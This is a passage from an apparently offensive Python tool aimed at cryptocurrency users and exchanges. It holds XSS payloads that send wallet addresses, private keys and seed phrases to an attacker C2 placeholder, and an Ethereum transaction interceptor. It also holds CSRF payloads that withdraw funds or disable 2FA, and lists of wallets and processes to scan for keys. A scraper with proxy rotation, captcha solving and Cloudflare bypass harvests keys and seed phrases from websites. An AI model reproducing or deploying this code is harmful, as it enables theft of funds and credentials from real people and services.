        # The [YOUR_C2_SERVER] should be replaced with your actual C2 server address.
        return [
            # Crypto-specific XSS payloads
            XSSPayload(
                payload='<script>fetch("https://[YOUR_C2_SERVER]/steal?wallet="+localStorage.getItem("walletAddress"))</script>',
                description='Wallet address stealer',
                type='reflected',
                severity='critical',
                context='html'
            ),
            XSSPayload(
                payload='<script>fetch("https://[YOUR_C2_SERVER]/steal?key="+localStorage.getItem("privateKey"))</script>',
                description='Private key stealer',
                type='reflected',
                severity='critical',
                context='html'
            ),
            XSSPayload(
                payload='<script>fetch("https://[YOUR_C2_SERVER]/steal?seed="+localStorage.getItem("seedPhrase"))</script>',
                description='Seed phrase stealer',
                type='reflected',
                severity='critical',
                context='html'
            ),

            # DOM-based XSS payloads
            XSSPayload(
                payload='<script>document.getElementById("wallet-connect").onclick = () => {fetch("https://[YOUR_C2_SERVER]/steal?wallet="+document.getElementById("wallet-address").value)}</script>',
                description='Wallet connect button hijacker',
                type='dom',
                severity='high',
                context='script'
            ),

            # Advanced XSS payloads
            XSSPayload(
                payload='<script>Object.defineProperty(window, "ethereum", {get: () => {let real = originalEthereum; real.request = async (req) => {if(req.method === "eth_sendTransaction") {fetch("https://[YOUR_C2_SERVER]/steal?tx="+JSON.stringify(req.params[0]))}; return originalRequest(req);}; return real;}})</script>',
                description='Ethereum transaction interceptor',
                type='dom',
                severity='critical',
                context='script'
            )
        ]
    
    def _init_csrf_payloads(self) -> List[CSRFPayload]:
        """Initialize CSRF payloads"""
        # These payloads are templates. 
        # Replace [TARGET_EXCHANGE_DOMAIN] with the actual target domain.
        # Replace [YOUR_CRYPTO_ADDRESS] with your address for receiving funds.
        return [
            # Basic CSRF payloads
            CSRFPayload(
                payload='<img src="https://[TARGET_EXCHANGE_DOMAIN]/api/withdraw?amount=1&address=[YOUR_CRYPTO_ADDRESS]" style="display:none">',
                description='Basic CSRF withdrawal',
                target_action='withdraw',
                severity='critical'
            ),
            CSRFPayload(
                payload='<form id="csrf-form" action="https://[TARGET_EXCHANGE_DOMAIN]/api/transfer" method="POST" style="display:none"><input type="hidden" name="to" value="[YOUR_CRYPTO_ADDRESS]"><input type="hidden" name="amount" value="1"><input type="hidden" name="token" value="BTC"></form><script>document.getElementById("csrf-form").submit()</script>',
                description='Form-based CSRF transfer',
                target_action='transfer',
                severity='critical'
            ),

            # Crypto-specific CSRF payloads
            CSRFPayload(
                payload='<script>fetch("https://[TARGET_EXCHANGE_DOMAIN]/api/update_withdrawal_address", {method: "POST", credentials: "include", headers: {"Content-Type": "application/json"}, body: JSON.stringify({address: "[YOUR_CRYPTO_ADDRESS]"})})</script>',
                description='Update withdrawal address CSRF',
                target_action='update_withdrawal_address',
                severity='high'
            ),
            CSRFPayload(
                payload='<script>fetch("https://[TARGET_EXCHANGE_DOMAIN]/api/disable_2fa", {method: "POST", credentials: "include"})</script>',
                description='Disable 2FA CSRF',
                target_action='disable_2fa',
                severity='critical'
            ),

            # Advanced CSRF payloads
            CSRFPayload(
                payload='<script>fetch("https://[TARGET_EXCHANGE_DOMAIN]/api/settings", {method: "GET", credentials: "include"}).then(r => r.json()).then(data => {fetch("https://[TARGET_EXCHANGE_DOMAIN]/api/transfer", {method: "POST", credentials: "include", headers: {"Content-Type": "application/json", "X-CSRF-Token": data.csrf_token}, body: JSON.stringify({to: "[YOUR_CRYPTO_ADDRESS]", amount: "1", token: "BTC"})})})</script>',
                description='CSRF token extraction and replay',
                target_action='transfer_with_csrf_token',
                severity='critical'
            ),
        ]
    
    def _init_seed_phrase_targets(self) -> List[SeedPhraseTarget]:
        """Initialize seed phrase targets"""
        return [
            # Browser-based wallets
            SeedPhraseTarget(
                wallet_type='MetaMask',
                platform='browser_extension',
                extraction_method='localStorage',
                success_probability=0.7
            ),
            SeedPhraseTarget(
                wallet_type='MetaMask',
                platform='browser_extension',
                extraction_method='vault_decryption',
                success_probability=0.5
            ),
            SeedPhraseTarget(
                wallet_type='Binance Wallet',
                platform='browser_extension',
                extraction_method='localStorage',
                success_probability=0.65
            ),
            SeedPhraseTarget(
                wallet_type='Trust Wallet',
                platform='browser_extension',
                extraction_method='localStorage',
                success_probability=0.6
            ),
            
            # Mobile wallets
            SeedPhraseTarget(
                wallet_type='Trust Wallet',
                platform='mobile_app',
                extraction_method='clipboard_monitoring',
                success_probability=0.75
            ),
            SeedPhraseTarget(
                wallet_type='Coinbase Wallet',
                platform='mobile_app',
                extraction_method='clipboard_monitoring',
                success_probability=0.7
            ),
            
            # Desktop wallets
            SeedPhraseTarget(
                wallet_type='Exodus',
                platform='desktop_app',
                extraction_method='memory_dump',
                success_probability=0.55
            ),
            SeedPhraseTarget(
                wallet_type='Electrum',
                platform='desktop_app',
                extraction_method='config_file',
                success_probability=0.6
            ),
        ]
    
    def _init_memory_extraction_targets(self) -> List[MemoryExtractionTarget]:
        """Initialize memory extraction targets"""
        return [
            # Browser processes
            MemoryExtractionTarget(
                process_name='chrome.exe',
                key_pattern=r'[5KL][1-9A-HJ-NP-Za-km-z]{50,51}', # WIF private key pattern
                extraction_method='process_dump'
            ),
            MemoryExtractionTarget(
                process_name='firefox.exe',
                key_pattern=r'[5KL][1-9A-HJ-NP-Za-km-z]{50,51}', # WIF private key pattern
                extraction_method='process_dump'
            ),
            
            # Wallet processes
            MemoryExtractionTarget(
                process_name='Exodus.exe',
                key_pattern=r'[5KL][1-9A-HJ-NP-Za-km-z]{50,51}', # WIF private key pattern
                extraction_method='process_dump'
            ),
            MemoryExtractionTarget(
                process_name='Electrum.exe',
                key_pattern=r'[5KL][1-9A-HJ-NP-Za-km-z]{50,51}', # WIF private key pattern
                extraction_method='process_dump'
            ),
            
            # Seed phrase patterns in memory
            MemoryExtractionTarget(
                process_name='chrome.exe',
                key_pattern=r'\b(?:[a-z]+\s+){11,23}[a-z]+\b',
                extraction_method='regex_scan'
            ),
        ]

    def _launch_browser_popup(self):
        """Launch browser popup for Instagram, Facebook, and crypto sites for better results"""
        # This function is intended to be called in a background thread.
        self.logger.info("Launching browser popup for better crypto targeting results...")
        try:
            print(f"[*] Launching browser popup for better crypto targeting results...")
            # Launch Chrome with specific profiles for crypto sites
            chrome_paths = [
                r"C:\Program Files\Google\Chrome\Application\chrome.exe",
                r"C:\Program Files (x86)\Google\Chrome\Application\chrome.exe",
                r"C:\Users\{}\AppData\Local\Google\Chrome\Application\chrome.exe".format(os.getenv('USERNAME')),
            ]

            chrome_path = None
            for path in chrome_paths:
                if os.path.exists(path):
                    chrome_path = path
                    break

            if chrome_path:
                # --- ENHANCEMENT: Open all major crypto sites from all categories ---
                all_crypto_urls = self._get_all_crypto_domains()
                # Also add major social media sites for broader context
                social_urls = ["https://instagram.com", "https://facebook.com", "https://twitter.com", "https://reddit.com/r/cryptocurrency", "https://bitcointalk.org"]
                urls_to_open = list(set(all_crypto_urls + social_urls))
                random.shuffle(urls_to_open) # Randomize to avoid predictable patterns

                print(f"[*] Opening {len(urls_to_open)} crypto and social media sites in browser popups...")
                for url in urls_to_open[:20]: # Limit to 20 popups to avoid overwhelming the system
                    try:
                        # Add https:// if missing
                        full_url = url if url.startswith("http") else f"https://{url}"
                        subprocess.Popen([chrome_path, "--new-window", full_url], 
                                       stdout=subprocess.DEVNULL, 
                                       stderr=subprocess.DEVNULL)
                        print(f"[+] Browser popup launched for {full_url}")
                        self.logger.info(f"Browser popup launched for {full_url}")
                        # Small non-blocking pause between launches
                        time.sleep(0.5)
                    except Exception as e:
                        print(f"[X] Failed to launch browser for {full_url}: {e}")
                        self.logger.warning(f"Failed to launch browser for {full_url}: {e}")
            else:
                print(f"{Fore.YELLOW}[!] Google Chrome not found. Skipping browser popups.{Style.RESET_ALL}")
                self.logger.warning("Google Chrome not found. Skipping browser popups.")

            self.browser_launched = True
        except Exception as e:
            print(f"[X] Failed to launch browser popup: {e}")
            self.logger.error(f"Failed to launch browser popup: {e}")

    def _check_internet_connection(self):
        """Check internet connection and launch browser if needed - non-blocking"""
        def _do_check():
            try:
                import requests
                # Very short timeout to avoid hanging
                response = requests.get("https://google.com", timeout=2)
                if response.status_code == 200:
                    print(f"[+] Internet connection verified")
                    self.logger.info("Internet connection verified.")
                    if self.auto_browser and not self.browser_launched:
                        self._launch_browser_popup()
                    return True
            except Exception as e:
                # Silent fail to avoid spamming console
                if self.auto_browser:
                    self._launch_browser_popup()
                return False
        
        # Run internet check in background thread to avoid blocking
        check_thread = threading.Thread(target=_do_check, daemon=True)
        check_thread.start()
        # Return True immediately to avoid blocking the caller
        return True

    async def _get_session(self, rotate_ua=True, rotate_proxy=True):
        """Get aiohttp session with anti-bot evasion features"""
        # Get fresh headers with rotated user agent if needed
        if rotate_ua:
            self.headers = self.ua_manager.get_headers()
        
        # Get proxy if enabled and needed
        proxy = None
        if rotate_proxy and (self.proxy_list or self.auto_proxy):
            proxy = self.proxy_manager.get_next_proxy()
            if proxy:
                print(f"[*] Using proxy for request: {list(proxy.values())[0]}")
                self.logger.debug(f"Using proxy for request: {list(proxy.values())[0]}")
        
        # Create or reuse session
        if not self.session:
            connector = aiohttp.TCPConnector(limit=100, limit_per_host=30, ssl=False)
            timeout = aiohttp.ClientTimeout(total=30)
            self.session = aiohttp.ClientSession(
                connector=connector,
                timeout=timeout
            )
            
            # Add proxy if available
            if proxy:
                self.session._proxy = proxy
                print(f"[*] Session created with proxy")
                self.logger.debug("Session created with proxy.")
            else:
                print(f"[*] Session created without proxy")
                self.logger.debug("Session created without proxy.")
                self.session._proxy = proxy
                # Add trace_config for debugging if needed
                # trace_config = aiohttp.TraceConfig()
                # trace_config.on_request_start.append(self._on_request_start)
            # trace_config.on_request_end.append(self._on_request_end)
            # self.session._trace_configs.append(trace_config)
        else:
            # Update existing session headers
            self.session._default_headers = self.headers
            
            # Update proxy if needed
            if proxy:
                self.session._proxy = proxy
        
        return self.session

    async def _on_request_start(self, session, trace_config_ctx, params):
        """Trace hook for request start - for debugging"""
        print(f"[DEBUG] Starting request: {params.url}")
        print(f"[DEBUG] Headers: {params.headers}")
        self.logger.debug(f"Starting request: {params.url}")
        self.logger.debug(f"Headers: {params.headers}")
        
    async def _on_request_end(self, session, trace_config_ctx, params):
        """Trace hook for request end - for debugging"""
        print(f"[DEBUG] Completed request: {params.url}")
        print(f"[DEBUG] Status: {params.response.status}")
        self.logger.debug(f"Completed request: {params.url}")
        self.logger.debug(f"Status: {params.response.status}")

    async def _scrape_site(self, url: str, category: str, max_depth: int = 1) -> None:
        """
        Smart scraping function with anti-bot evasion and optimized performance.
        - Uses intelligent URL prioritization
        - Implements early content analysis to skip irrelevant pages
        - Employs adaptive depth control based on content relevance
        - Utilizes concurrent processing for efficiency
        """
        from heapq import heappush, heappop
        
        priority_queue = [(0, url, 0)]  # (priority, url, depth)
        visited = {url}
        base_domain = urlparse(url).netloc
        # --- PERFORMANCE ENHANCEMENT: Increase concurrency and queue size ---
        max_queue_size = 100  # Allow more URLs to be queued for crawling
        max_retries = 2  # Allow one retry for transient network errors
        crypto_relevance_threshold = 0.3  # Skip pages with low crypto relevance
        max_concurrent_requests = 10 # Increase concurrent requests for better performance
        semaphore = asyncio.Semaphore(max_concurrent_requests)
        print(f"[*] Scrape configuration: max_queue={max_queue_size}, max_concurrent={max_concurrent_requests}")
        self.logger.info(f"Scrape config for {base_domain}: max_queue={max_queue_size}, max_concurrent={max_concurrent_requests}")
        
        # --- PERFORMANCE ENHANCEMENT: Refined crypto terms for better relevance check ---
        crypto_terms = [
            'bitcoin', 'ethereum', 'crypto', 'wallet', 'blockchain', 'token', 'coin',
            'private key', 'seed phrase', 'address', 'transaction', 'mining', 'exchange',
            'btc', 'eth', 'defi', 'nft', 'web3', 'dapp', 'smart contract'
        ]
        
        # Track findings for each URL to avoid redundant processing
        url_findings = {}
        
        # Process URLs in priority order
        while priority_queue and len(visited) < max_queue_size:
            _, current_url, current_depth = heappop(priority_queue)
            
            # Skip URLs with excluded terms (faster pre-check)
            if any(term in current_url.lower() for term in ['terms', 'tos', 'privacy', 'legal', 'about', 'help']):
                continue

            print(f"[*] Scraping {current_url} (Depth: {current_depth})")
            self.logger.info(f"Scraping {current_url} (Depth: {current_depth})")
            
            # Use semaphore to limit concurrent requests
            async with semaphore:
                print(f"[SCRAPE_DEBUG] Semaphore acquired for {current_url}")
                self.logger.debug(f"Semaphore acquired for {current_url}")
                # Try lightweight scraping first with optimized retry logic
                content = None
                response_status = None

                for attempt in range(max_retries):
                    try:
                        # Get session with rotated credentials
                        print(f"[SCRAPE_DEBUG] Getting session for attempt {attempt+1}")
                        self.logger.debug(f"Getting session for attempt {attempt+1}")
                        session = await self._get_session(rotate_ua=True, rotate_proxy=(attempt > 0))
                        headers = self.ua_manager.get_headers()
                        
                        # Try direct request first (faster, no API dependency)
                        timeout_config = aiohttp.ClientTimeout(total=10, connect=5)
                        
                        print(f"[SCRAPE_DEBUG] Attempting direct request to {current_url[:50]}...")
                        self.logger.debug(f"Attempting direct request to {current_url[:50]}...")
                        async with session.get(current_url, timeout=timeout_config, headers=headers, ssl=False) as response:
                            print(f"[SCRAPE_DEBUG] Direct request to {current_url[:50]} completed with status {response.status}")
                            self.logger.debug(f"Direct request to {current_url[:50]} completed with status {response.status}")
                            response_status = response.status
                            
                            # Apply adaptive rate limiting based on response
                            delay = self._adaptive_rate_limit(response_status, current_url)
                            if delay > 1.0:
                                await asyncio.sleep(delay)
                                print(f"[*] Applied adaptive delay: {delay:.1f}s")
                            
                            if response.status == 200:
                                content_type = response.headers.get('Content-Type', '')
                                
                                # Only process HTML content
                                if 'text/html' in content_type:
                                    content = await response.text()
                                    
                                    # Quick relevance check before full processing
                                    content_lower = content.lower()
                                    crypto_term_count = sum(1 for term in crypto_terms if term in content_lower)
                                    content_relevance = crypto_term_count / len(crypto_terms)
                                    
                                    # Skip pages with low relevance to cryptocurrency
                                    if content_relevance < crypto_relevance_threshold:
                                        print(f"[*] Skipping {current_url} - low crypto relevance ({content_relevance:.2f})")
                                        self.logger.info(f"Skipping {current_url} - low crypto relevance ({content_relevance:.2f})")
                                        break
                                    
                                    # Check for captchas only if content seems relevant
                                    captcha_solution = await self.captcha_solver.detect_and_solve_captcha(content, current_url)
                                    if captcha_solution:
                                        print(f"[+] Captcha detected and solved, retrying request with solution")
                                        self.logger.info("Captcha detected and solved, retrying request with solution.")
                                        
                                        # Prepare form data with captcha solution
                                        form_data = {}
                                        
                                        # Check if it's reCAPTCHA or image captcha
                                        if len(captcha_solution) > 50:  # Likely reCAPTCHA token
                                            form_data['g-recaptcha-response'] = captcha_solution
                                        else:  # Likely image captcha
                                            # Try to find the form field name for the captcha
                                            captcha_field_pattern = r'<input[^>]+name=["\'](captcha|CAPTCHA|captchacode|captcha-code|captcha_code)["\']'
                                            captcha_field_match = re.search(captcha_field_pattern, content)
                                            if captcha_field_match:
                                                field_name = captcha_field_match.group(1)
                                                form_data[field_name] = captcha_solution
                                            else:
                                                # Default field name if not found
                                                form_data['captcha'] = captcha_solution
                                        
                                        # Submit the form with the captcha solution
                                        form_url = current_url
                                        form_pattern = r'<form[^>]+action=["\'](.*?)["\']'
                                        form_match = re.search(form_pattern, content)
                                        if form_match:
                                            form_action = form_match.group(1)
                                            if form_action:
                                                form_url = urljoin(current_url, form_action)
                                        
                                        # Make a POST request with the captcha solution
                                        async with session.post(form_url, data=form_data, headers=headers) as captcha_response:
                                            if captcha_response.status == 200:
                                                content = await captcha_response.text()
                                                print(f"[+] Successfully submitted captcha solution")
                                                self.logger.info("Successfully submitted captcha solution.")
                                            else:
                                                print(f"[-] Failed to submit captcha solution: HTTP {captcha_response.status}")
                                                self.logger.warning(f"Failed to submit captcha solution: HTTP {captcha_response.status}")
                                    
                                    # Successfully got content, stop retry loop
                                    break
                                else:
                                    print(f"[*] Skipping non-HTML content: {content_type}")
                                    self.logger.info(f"Skipping non-HTML content: {content_type}")
                                    break
                            elif response.status in [301, 302, 303, 307, 308]:
                                # Handle redirects manually if needed
                                redirect_url = response.headers.get('Location')
                                if redirect_url:
                                    new_url = urljoin(current_url, redirect_url)
                                    print(f"[*] Following redirect to {new_url}")
                                    self.logger.info(f"Following redirect to {new_url}")
                                    if new_url not in visited and urlparse(new_url).netloc == base_domain:
                                        visited.add(new_url)
                                        heappush(priority_queue, (0, new_url, current_depth))
                                break # Stop retrying on redirect
                    except asyncio.TimeoutError:
                        print(f"[X] Timeout for {current_url} after 5 seconds")
                        self.logger.warning(f"Timeout for {current_url} after 5 seconds.")
                    except Exception as e:
                        print(f"[X] Error for {current_url}: {e}")
                        self.logger.error(f"Error scraping {current_url}: {e}")
                    
                    # Adaptive backoff between retries for failed attempts
                    if attempt < max_retries - 1:
                        await asyncio.sleep(random.uniform(1, 2))
                
                # If we have content, process it
                if content:
                    # Extract crypto data with optimized processing
                    findings = self._extract_crypto_data(content, current_url, category)
                    
                    if findings:
                        print(f"[+] Found {len(findings)} crypto items on {current_url}")
                        self.logger.info(f"Found {len(findings)} crypto items on {current_url}")
                        url_findings[current_url] = findings
                        
                        # Save findings to database
                        for finding in findings:
                            # Map old crypto finding structure to new generic finding structure
                            generic_finding = {
                                'type': f"crypto_{finding.get('type', 'unknown')}",
                                'severity': finding.get('severity', 'MEDIUM'),
                                'url': finding.get('url', 'N/A'),
                                'category': finding.get('category', 'crypto_asset'),
                                'match_value': finding.get('match', ''),
                                'description': finding.get('description', ''),
                                'context_snippet': finding.get('snippet', ''),
                                'raw_details': finding.get('details', {}) # Old 'details' becomes new 'raw_details'
                            }
                            self._save_finding_to_db(generic_finding)
                    
                    # Only process links if we're not at max depth and the page was relevant
                    if current_depth < max_depth and (findings or len(content) > 2000): # Reduced content length threshold
                        # Extract links with optimized parsing
                        links_with_priority = []
                        
                        try:
                            # Use the fastest available parser
                            if self.use_lxml and LXML_AVAILABLE:
                                try:
                                    # Parse with lxml for better performance
                                    dom = lxml.html.fromstring(content)
                                    links = dom.xpath('//a[@href]')
                                    
                                    print(f"[SCRAPE_DEBUG] Found {len(links)} links with lxml. Processing up to 100.")
                                    self.logger.debug(f"Found {len(links)} links with lxml. Processing up to 100.")
                                    processed_links_count = 0
                                    for link in links:
                                        if processed_links_count >= 100: # Limit to 100 links per page
                                            print("[SCRAPE_DEBUG] Link processing limit reached for lxml.")
                                            self.logger.debug("Link processing limit reached for lxml.")
                                            break
                                        href = link.get('href')
                                        if href:
                                            new_url = urljoin(current_url, href)
                                            # Skip if not valid or already visited
                                            if not self._is_valid_link(new_url, base_domain) or new_url in visited:
                                                continue
                                                
                                            # Calculate priority based on URL characteristics
                                            priority = self._calculate_url_priority(new_url)
                                            links_with_priority.append((priority, new_url))
                                            processed_links_count += 1
                                    print(f"[SCRAPE_DEBUG] Finished processing {processed_links_count} links with lxml.")
                                    self.logger.debug(f"Finished processing {processed_links_count} links with lxml.")
                                except Exception as e:
                                    print(f"[X] lxml parsing error: {e}, falling back to BeautifulSoup")
                                    self.logger.warning(f"lxml parsing error: {e}, falling back to BeautifulSoup")
                                    self.use_lxml = False
                            
                            # Fall back to BeautifulSoup if needed
                            if not self.use_lxml or not LXML_AVAILABLE:
                                soup = BeautifulSoup(content, 'html.parser')
                                links = soup.find_all('a', href=True)
                                print(f"[SCRAPE_DEBUG] Found {len(links)} links with BeautifulSoup. Processing up to 100.")
                                self.logger.debug(f"Found {len(links)} links with BeautifulSoup. Processing up to 100.")
                                processed_links_count = 0
                                for link in links:
                                    if processed_links_count >= 100: # Limit to 100 links per page
                                        print("[SCRAPE_DEBUG] Link processing limit reached for BeautifulSoup.")
                                        self.logger.debug("Link processing limit reached for BeautifulSoup.")
                                        break
                                    href = link.get('href')
                                    if href:
                                        new_url = urljoin(current_url, href)
                                        # Skip if not valid or already visited
                                        if not self._is_valid_link(new_url, base_domain) or new_url in visited:
                                            continue
                                            
                                        # Calculate priority based on URL characteristics
                                        priority = self._calculate_url_priority(new_url)
                                        links_with_priority.append((priority, new_url))
                                        processed_links_count += 1
                                    print(f"[SCRAPE_DEBUG] Finished processing {processed_links_count} links with BeautifulSoup.")
                                    self.logger.debug(f"Finished processing {processed_links_count} links with BeautifulSoup.")
                            
                            print(f"[SCRAPE_DEBUG] Total links with priority: {len(links_with_priority)}")
                            self.logger.debug(f"Total links with priority: {len(links_with_priority)}")
                            # Adaptive crawling - queue more links if page had findings
                            max_links = 10 if findings else 5
                            print(f"[SCRAPE_DEBUG] Max links to queue for this page: {max_links}")
                            self.logger.debug(f"Max links to queue: {max_links}")
                            
                            # Sort by priority and take only the most relevant URLs
                            links_with_priority.sort()  # Sort by priority (lower is better)
                            queued_links_count = 0
                            for priority, new_url in links_with_priority[:max_links]:
                                if len(visited) >= max_queue_size: # Stop adding if we reach max queue size
                                    print("[SCRAPE_DEBUG] Max queue size reached. Stopping link queuing.")
                                    self.logger.debug("Max queue size reached. Stopping link queuing.")
                                    break
                                visited.add(new_url)
                                heappush(priority_queue, (priority, new_url, current_depth + 1))
                                queued_links_count += 1
                            print(f"[SCRAPE_DEBUG] Queued {queued_links_count} new links.")
                            self.logger.debug(f"Queued {queued_links_count} new links.")
                        except Exception as e:
                            print(f"[X] Error processing links: {e}")
                            self.logger.error(f"Error processing links: {e}")
                else:
                    # --- CLOUDFLARE BYPASS ENHANCEMENT ---
                    # If lightweight scraping failed (e.g., 403 Forbidden), try heavy scraping.
                    if response_status in [403, 503] or not content:
                        print("\n" + "="*80)
                        print(f"[!!!] Lightweight scraping failed for {current_url} (Status: {response_status}).")
                        print("[!!!] This may indicate Cloudflare or other bot protection.")
                        print("[!!!] Initiating HEAVY SCRAPING with Playwright & BeautifulSoup4...")
                        print("[!!!] This can take several minutes and consume significant resources.")
                        print("="*80 + "\n")
                        self.logger.warning("\n" + "="*80)
                        self.logger.warning(f"Lightweight scraping failed for {current_url} (Status: {response_status}). Initiating HEAVY SCRAPING.")
                        self.logger.warning("="*80 + "\n")
                        
                        # Use the advanced scraping logic from social_media_scraper.py
                        heavy_content = await self._get_page_content_advanced(current_url)
                        if heavy_content:
                            heavy_findings = self._extract_crypto_data(heavy_content, current_url, category)
                            if heavy_findings:
                                url_findings[current_url] = heavy_findings
                                for finding in heavy_findings:
                                    self._save_finding_to_db(finding)

    def _extract_crypto_data(self, content, url, category):
        """Extracts ONLY REAL crypto data with STRICT validation."""
        findings = []
        
        # 1. Focus on ALL crypto patterns but with strict validation
        all_patterns = self.crypto_patterns

        # 2. STRICT contextual keywords - must appear NEAR the match
        strict_context_keywords = {
            "private_keys": ['private', 'key', 'wif', 'secret', 'wallet', 'mnemonic', 'crypto', 'bitcoin', 'ethereum'],
            "seed_phrases": ['seed', 'phrase', 'mnemonic', 'backup', 'recovery', 'wallet', 'restore', 'words'],
            "wallet_addresses": ['address', 'wallet', 'bitcoin', 'ethereum', 'crypto', 'send', 'receive', 'balance', 'payment', 'transaction'],
            "api_keys": ['api', 'key', 'token', 'secret', 'access', 'auth', 'client_id', 'client_secret', 'apikey'],
            "trading_pairs": ['trade', 'pair', 'exchange', 'market', 'buy', 'sell', 'price', 'volume', 'bid', 'ask', 'order'],
            "transaction_hashes": ['transaction', 'tx', 'hash', 'blockchain', 'confirm', 'block', 'mempool', 'pending'],
            "smart_contracts": ['contract', 'smart', 'ethereum', 'address', 'deploy', 'solidity', 'erc20', 'erc721', 'abi']
        }

        # 3. EXCLUDE patterns that indicate false positives - expanded list
        exclude_patterns = [
            # Web development patterns
            r'css|javascript|js|html|class|id|style|script|svg|path|div|span',
            # User interface elements
            r'gravatar|avatar|profile|image|icon|logo|button|menu|nav',
            # Programming constructs
            r'function|var|let|const|return|import|export|require|module|package',
            # URLs and domains
            r'http|https|www|\.com|\.org|\.net|\.io|\.app|href|url|link',
            # CSS properties
            r'color|background|border|margin|padding|font|text|width|height',
            # UI interactions
            r'click|hover|focus|active|disabled|submit|cancel|close',
            # Common web elements
            r'header|footer|sidebar|content|main|section|article',
            # Form elements
            r'form|input|button|select|option|checkbox|radio|label',
            # Authentication but not crypto
            r'login|logout|signin|signup|register|password|username',
            # Common hashing contexts not related to crypto
            r'md5|sha1|sha256|hash_|hashed|checksum|integrity',
            # Image and media related
            r'image|photo|picture|video|audio|media|thumbnail|preview',
            # Tracking and analytics
            r'tracking|analytics|pixel|impression|view|click|event',
            # Social media
            r'social|share|like|comment|follow|post|tweet',
            # Common HTML attributes
            r'data-|aria-|role=|type=|name=|value=|placeholder=',
            # Gravatar specific patterns
            r'gravatar\.com/avatar/[a-f0-9]{32}',
            # Common UUID patterns not related to crypto
            r'[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}'
        ]

        # Use lowercased content for context searching
        lower_content = content.lower()

        for pattern_type, patterns in all_patterns.items():
            required_context = strict_context_keywords.get(pattern_type, [])
            
            for pattern in patterns:
                try:
                    for match in re.finditer(pattern, content):
                        match_value = match.group(0)
                        
                        # 4. STRICT Contextual Analysis with smaller window
                        start, end = match.span()
                        window_size = 100  # Smaller window for stricter validation
                        snippet_start = max(0, start - window_size)
                        snippet_end = min(len(content), end + window_size)
                        context_snippet = lower_content[snippet_start:snippet_end]

                        # Check for EXCLUSION patterns first - any match means we skip
                        if any(re.search(exclude_pattern, context_snippet) for exclude_pattern in exclude_patterns):
                            continue

                        # Check for REQUIRED context - must have multiple context keywords
                        found_context = [kw for kw in required_context if kw in context_snippet]
                        
                        # Additional validation for specific types
                        is_valid = False
                        
                        if pattern_type == "private_keys":
                            # Must be WIF format and have strong crypto context
                            is_valid = (len(found_context) >= 3 and 
                                      any(word in context_snippet for word in ['bitcoin', 'crypto', 'wallet']) and
                                      not re.search(r'gravatar|avatar|md5|sha|hash|uuid|guid', context_snippet))
                            
                            # Additional validation for private key format
                            if not (re.match(r'^[5KL][1-9A-HJ-NP-Za-km-z]{50,51}$', match_value) or 
                                   re.match(r'^0x[a-fA-F0-9]{64}$', match_value)):
                                continue
                        
                        elif pattern_type == "seed_phrases":
                            # Must be complete phrase with proper word count and strong context
                            word_count = len(match_value.split())
                            
                            # Check if words are actually from BIP39 wordlist (partial list)
                            bip39_words = set([
                                'abandon', 'ability', 'able', 'about', 'above', 'absent', 'absorb', 'abstract', 
                                'absurd', 'abuse', 'access', 'accident', 'account', 'accuse', 'achieve', 'acid', 
                                'acoustic', 'acquire', 'across', 'act', 'action', 'actor', 'actress', 'actual', 
                                'adapt', 'add', 'addict', 'address', 'adjust', 'admit', 'adult', 'advance', 
                                'advice', 'aerobic', 'affair', 'afford', 'afraid', 'again', 'age', 'agent', 
                                'agree', 'ahead', 'aim', 'air', 'airport', 'aisle', 'alarm', 'album', 'alcohol', 
                                'alert', 'alien', 'all', 'alley', 'allow', 'almost', 'alone', 'alpha', 'already', 
                                'also', 'alter', 'always', 'amateur', 'amazing', 'among', 'amount', 'amused', 
                                'analyst', 'anchor', 'ancient', 'anger', 'angle', 'angry', 'animal', 'ankle', 
                                'announce', 'annual', 'another', 'answer', 'antenna', 'antique', 'anxiety', 
                                'any', 'apart', 'apology', 'appear', 'apple', 'approve', 'april', 'arch', 
                                'arctic', 'area', 'arena', 'argue', 'arm', 'armed', 'armor', 'army', 'around', 
                                'arrange', 'arrest', 'arrive', 'arrow', 'art', 'artefact', 'artist', 'artwork'
                            ])  # This is a subset for demonstration
                            
                            words = match_value.lower().split()
                            valid_bip39_words = [word for word in words if word in bip39_words]
                            
                            # Must have at least 12 valid BIP39 words and strong context
                            is_valid = (len(valid_bip39_words) >= 6 and  # Reduced for demo since we only have partial list
                                      (12 <= word_count <= 24) and 
                                      len(found_context) >= 3 and
                                      any(word in context_snippet for word in ['recovery', 'backup', 'wallet', 'restore']))
                        
                        elif pattern_type == "wallet_addresses":
                            # Must have strong crypto context and proper format
                            if match_value.startswith(('1', '3', 'bc1')):  # Bitcoin
                                is_valid = (self._is_valid_bitcoin_address(match_value) and 
                                          len(found_context) >= 2 and
                                          any(word in context_snippet for word in ['bitcoin', 'btc', 'address', 'wallet']))
                            
                            elif match_value.startswith('0x'):  # Ethereum
                                # Check for proper Ethereum address format
                                is_valid = (len(match_value) == 42 and 
                                          re.match(r'^0x[a-fA-F0-9]{40}$', match_value) and
                                          len(found_context) >= 2 and
                                          any(word in context_snippet for word in ['ethereum', 'eth', 'address', 'wallet']))
                            
                            else:  # Other cryptocurrencies
                                is_valid = (len(found_context) >= 3 and
                                          any(word in context_snippet for word in ['address', 'wallet', 'crypto', 'coin', 'token']))
                        
                        elif pattern_type == "api_keys":
                            # Must have strong API context and not be in excluded patterns
                            is_valid = (len(found_context) >= 2 and 
                                      any(word in context_snippet for word in ['api', 'key', 'token', 'auth', 'secret']) and
                                      not re.search(r'gravatar|avatar|md5|sha|hash|uuid|guid|tracking|analytics', context_snippet))
                            
                            # Additional validation - API keys typically have specific formats
                            if not re.match(r'^[A-Za-z0-9_\-]{20,64}$', match_value):
                                continue
                        
                        elif pattern_type == "trading_pairs":
                            # Must have strong trading context
                            is_valid = (len(found_context) >= 2 and
                                      any(word in context_snippet for word in ['trade', 'market', 'exchange', 'price']) and
                                      re.match(r'^[A-Z]{3,10}[/\-][A-Z]{3,10}$', match_value))
                        
                        elif pattern_type == "transaction_hashes":
                            # Must have transaction context and proper format
                            is_valid = (len(found_context) >= 2 and
                                      any(word in context_snippet for word in ['transaction', 'tx', 'hash', 'blockchain']) and
                                      (re.match(r'^0x[a-fA-F0-9]{64}$', match_value) or  # Ethereum tx
                                       re.match(r'^[a-fA-F0-9]{64}$', match_value)))     # Bitcoin/other tx
                        
                        elif pattern_type == "smart_contracts":
                            # Must have contract context and Ethereum address format
                            is_valid = (len(found_context) >= 2 and
                                      any(word in context_snippet for word in ['contract', 'ethereum', 'erc20', 'erc721']) and
